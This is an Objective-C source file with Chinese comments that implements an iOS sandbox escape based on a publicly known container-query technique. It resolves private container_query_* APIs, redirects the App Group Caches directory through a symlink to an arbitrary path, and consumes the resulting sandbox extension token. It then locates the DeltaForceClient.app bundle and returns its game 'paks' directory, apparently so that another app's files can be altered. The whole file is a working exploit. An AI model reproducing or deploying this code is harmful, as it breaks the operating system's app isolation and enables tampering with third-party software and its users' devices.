//
//  SandboxEscape.m
//  基于 bad_query / worse_query 原理（forcequitOS PoC，公开技术）
//  通过 container_query_* 私有 API + 符号链接 获得目标路径的沙盒扩展
//

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <sandbox.h>
#import <sys/stat.h>
#import "SandboxEscape.h"

// ---- 私有 API 类型 ----
typedef void *CQ;
typedef void *CQR;

typedef CQ  (*fn_create)(void);
typedef void (*fn_set_class)(CQ, int);
typedef void (*fn_set_gid)(CQ, const char **);
typedef void (*fn_set_part)(CQ, int);
typedef CQR (*fn_get_single)(CQ);
typedef char *(*fn_copy_token)(CQR *);
typedef void (*fn_result_release)(CQR *);
typedef void (*fn_query_release)(CQ);

static void *gLib = NULL;
static fn_create        p_create = NULL;
static fn_set_class     p_set_class = NULL;
static fn_set_gid       p_set_gid = NULL;
static fn_set_part      p_set_part = NULL;
static fn_get_single    p_get_single = NULL;
static fn_copy_token    p_copy_token = NULL;
static fn_result_release p_result_release = NULL;
static fn_query_release p_query_release = NULL;

// 常量（对应文章 query_set_class(q,7) / query_set_part(q,3)）
static const int CLASS_APP_GROUP   = 7;
static const int PART_LIBRARY_CACHES = 3;

// 持有已消费的扩展句柄（必须活到进程结束）
static NSMutableArray<NSNumber *> *gHandles = nil;

BOOL SEInit(NSString **err) {
    if (p_create) return YES;
    const char *paths[] = {
        "/usr/lib/system/libsystem_containermanager.dylib",
        "/System/Library/PrivateFrameworks/ContainerManagerCommon.framework/ContainerManagerCommon",
        "/usr/lib/libcontainer.dylib",
        NULL
    };
    for (int i = 0; paths[i]; i++) {
        gLib = dlopen(paths[i], RTLD_NOW);
        if (gLib) break;
    }
    if (!gLib) { if (err) *err = @"无法加载 container manager 库"; return NO; }

    p_create         = (fn_create)dlsym(gLib, "container_query_create");
    p_set_class      = (fn_set_class)dlsym(gLib, "container_query_set_class");
    p_set_gid        = (fn_set_gid)dlsym(gLib, "container_query_set_group_identifiers");
    p_set_part       = (fn_set_part)dlsym(gLib, "container_query_set_part");
    p_get_single     = (fn_get_single)dlsym(gLib, "container_query_get_single_result");
    p_copy_token     = (fn_copy_token)dlsym(gLib, "container_copy_sandbox_token");
    p_result_release = (fn_result_release)dlsym(gLib, "container_query_result_release");
    p_query_release  = (fn_query_release)dlsym(gLib, "container_query_free");

    if (!p_create || !p_set_class || !p_set_gid || !p_set_part || !p_get_single || !p_copy_token) {
        if (err) *err = [NSString stringWithFormat:@"符号缺失 create=%p class=%p gid=%p part=%p single=%p token=%p",
                          (void*)p_create,(void*)p_set_class,(void*)p_set_gid,(void*)p_set_part,(void*)p_get_single,(void*)p_copy_token];
        return NO;
    }
    gHandles = [NSMutableArray array];
    return YES;
}

// 从 Info.plist / entitlements 读 App Group ID
static NSString *AppGroupID(void) {
    // 优先 entitlements 注入的 standard key
    NSArray *groups = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"AppGroups"];
    if (groups.count) return groups.firstObject;
    // 从 embedded.mobileprovision 读太麻烦，直接用 bundle id + ".group"
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    if (bid) return [@"group." stringByAppendingString:bid];
    return nil;
}

BOOL SEGrantPath(NSString *targetPath, NSString **err) {
    if (!SEInit(err)) return NO;
    NSString *gid = AppGroupID();
    if (!gid) { if (err) *err = @"拿不到 App Group ID"; return NO; }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSURL *groupURL = nil;
    @try {
        groupURL = [fm containerURLForSecurityApplicationGroupIdentifier:gid];
    } @catch (NSException *e) {
        if (err) *err = [@"App Group 访问异常: " stringByAppendingString:e.reason ?: @""];
        return NO;
    }
    if (!groupURL) {
        if (err) *err = [NSString stringWithFormat:@"App Group '%@' 容器不存在（签名时未启用 App Groups）", gid];
        return NO;
    }

    NSString *caches = [[groupURL path] stringByAppendingPathComponent:@"Library/Caches"];
    // 1. 删掉 Caches，改为符号链接指向目标
    [fm removeItemAtPath:caches error:nil];
    NSError *e1 = nil;
    if (![fm createSymbolicLinkAtPath:caches withDestinationPath:targetPath error:&e1]) {
        if (err) *err = [NSString stringWithFormat:@"符号链接失败: %@", e1.localizedDescription];
        return NO;
    }

    // 2. 查询 + 消费
    BOOL ok = NO;
    CQ q = p_create();
    if (q) {
        p_set_class(q, CLASS_APP_GROUP);
        const char *ids[] = { [gid UTF8String], NULL };
        p_set_gid(q, ids);
        p_set_part(q, PART_LIBRARY_CACHES);

        CQR *r = p_get_single(q);
        if (r) {
            char *token = p_copy_token(r);
            if (token) {
                int64_t h = sandbox_extension_consume(token);
                free(token);
                if (h >= 0) {
                    [gHandles addObject:@(h)];
                    ok = YES;
                } else {
                    if (err) *err = [NSString stringWithFormat:@"consume 失败 handle=%lld", h];
                }
            } else {
                if (err) *err = @"copy_sandbox_token 返回空";
            }
            if (p_result_release) p_result_release(r);
        } else {
            if (err) *err = @"查询无结果（符号链接未被跟随）";
        }
        if (p_query_release) p_query_release(q);
    }

    // 3. 恢复 Caches 目录（避免影响后续查询）
    [fm removeItemAtPath:caches error:nil];
    [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];

    return ok;
}

// 目标路径推导：从 Bundle 路径转实际可写路径
NSString *SEResolvePaksDir(NSString **err) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *base = @"/var/containers/Bundle/Application";
    NSString *realBase = @"/private/var/containers/Bundle/Application";
    NSArray *dirs = nil;
    for (NSString *b in @[realBase, base]) {
        if ([fm fileExistsAtPath:b]) { dirs = [fm contentsOfDirectoryAtPath:b error:nil]; break; }
    }
    if (!dirs) { if (err) *err = @"无法列出 Bundle 目录（需要沙盒扩展）"; return nil; }
    for (NSString *d in dirs) {
        for (NSString *b in @[realBase, base]) {
            NSString *app = [NSString stringWithFormat:@"%@/%@/DeltaForceClient.app", b, d];
            if ([fm fileExistsAtPath:app]) {
                return [app stringByAppendingPathComponent:@"cookeddata/deltaforce/content/paks"];
            }
        }
    }
    if (err) *err = @"未找到 DeltaForceClient.app";
    return nil;
}
